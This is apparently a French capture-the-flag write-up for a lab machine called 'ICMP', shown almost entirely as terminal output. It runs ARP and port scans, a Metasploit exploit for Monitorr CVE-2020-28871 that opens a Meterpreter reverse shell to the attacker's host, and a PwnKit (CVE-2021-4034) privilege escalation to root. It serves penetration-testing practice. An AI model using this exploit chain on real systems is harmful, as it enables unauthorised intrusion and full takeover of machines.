# ICMP

## 🖥️ **rNET**

Découverte d’hotes

```
┌──[m0rph3u5@parrot]─[~/Scripts]
└──╼ $sudo ./rNET.sh 
                                               
░       ░░░   ░░░  ░░        ░░        ░
▒  ▒▒▒▒  ▒▒    ▒▒  ▒▒  ▒▒▒▒▒▒▒▒▒▒▒  ▒▒▒▒
▓       ▓▓▓  ▓  ▓  ▓▓      ▓▓▓▓▓▓▓  ▓▓▓▓
█  ███  ███  ██    ██  ███████████  ████
█  ████  ██  ███   ██        █████  ████
                                                   
                                                
by M0rPH3U53

🔍 Scan ARP...100%
 
[+] Hotes 
 
┌────────────────┬───────────────────┬──────────────────────────────┐
│       🖥️       │         ⚙️        │              🏭              │
├────────────────┼───────────────────┼──────────────────────────────┤
│ 192.168.56.1   │ 0a:00:27:00:00:00 │ Unknown vendor               │
│ 192.168.56.2   │ 08:00:27:06:49:51 │ PCS Systemtechnik GmbH       │
│ 192.168.56.254 │ 08:00:27:05:87:b3 │ PCS Systemtechnik GmbH       │
└────────────────┴───────────────────┴──────────────────────────────┘
 
[+] Total: 3
```

&nbsp;

## <span style="color: #dddddd;">👁️</span> **Massap**

```
┌─[m0rph3u5@parrot]─[~/Documents]
└──╼ $sudo ./massap.sh

   *                                
 (  `                               
 )\))(      )             )         
((_)()\  ( /(  (   (   ( /(  `  )   
(_()((_) )(_)) )\  )\  )(_)) /(/(   
|  \/  |((_)_ ((_)((_)((_)_ ((_)_\  
| |\/| |/ _` |(_-<(_-</ _` || '_ \) 
|_|  |_|\__,_|/__//__/\__,_|| .__/  
                            |_|     

by M0rPH3U53
      
[i] IP: 192.168.56.254
[i] Rate: 1000
 
🔥 Masscan 192.168.56.254...100%
👁️ Nmap 192.168.56.254...100%
 
[+] 22/tcp open
[+] 80/tcp open
 
📋 Rapport --> /home/m0rph3u5/Massap
```

&nbsp;

## **<span style="color: #dddddd;">💥</span> Metasploit - monitorr_webshell_rce_cve_2020_28871**

```
[msf](Jobs:0 Agents:0) exploit(multi/http/monitorr_webshell_rce_cve_2020_28871) >> run
[*] Started reverse TCP handler on 192.168.56.149:4444 
[*] Running automatic check ("set AutoCheck false" to disable)
[+] The target is vulnerable. Monitorr version: 1.7.6m
[*] Executing PHP for php/meterpreter/reverse_tcp
[*] Sending stage (72676 bytes) to 192.168.56.254
[+] Deleted mgcvfaxwivvrlgh.php
[*] Meterpreter session 1 opened (192.168.56.149:4444 -> 192.168.56.254:39404) at 2026-12-15 19:33:50 +0000

(Meterpreter 1)(/var/www/html/mon/assets/data/usrimg) >
```

&nbsp;

## **🛰️ fullEx**

Élévation de privilège

```
www-data@icmp:/tmp/fullEx$ ./fullEx.sh -Linpeas

╔══════════╣ Checking Pkexec and Polkit (T1548.003,T1548.004,T1068)
╚ https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/interesting-groups-linux-pe/index.html#pe---method-2

══╣ Polkit Binary (T1548.003,T1068)
Pkexec binary found at: /usr/bin/pkexec
Pkexec binary has SUID bit set!
-rwsr-xr-x 1 root root 23288 Jan 15  2019 /usr/bin/pkexec
pkexec version 0.105
Potentially vulnerable to CVE-2021-4034 (PwnKit) - check distro patches

```

&nbsp;

Pwnkit

```
www-data@icmp:/tmp/fullEx$ ./fullEx.sh -PwnKit64
root@icmp:/tmp/fullEx# 
```
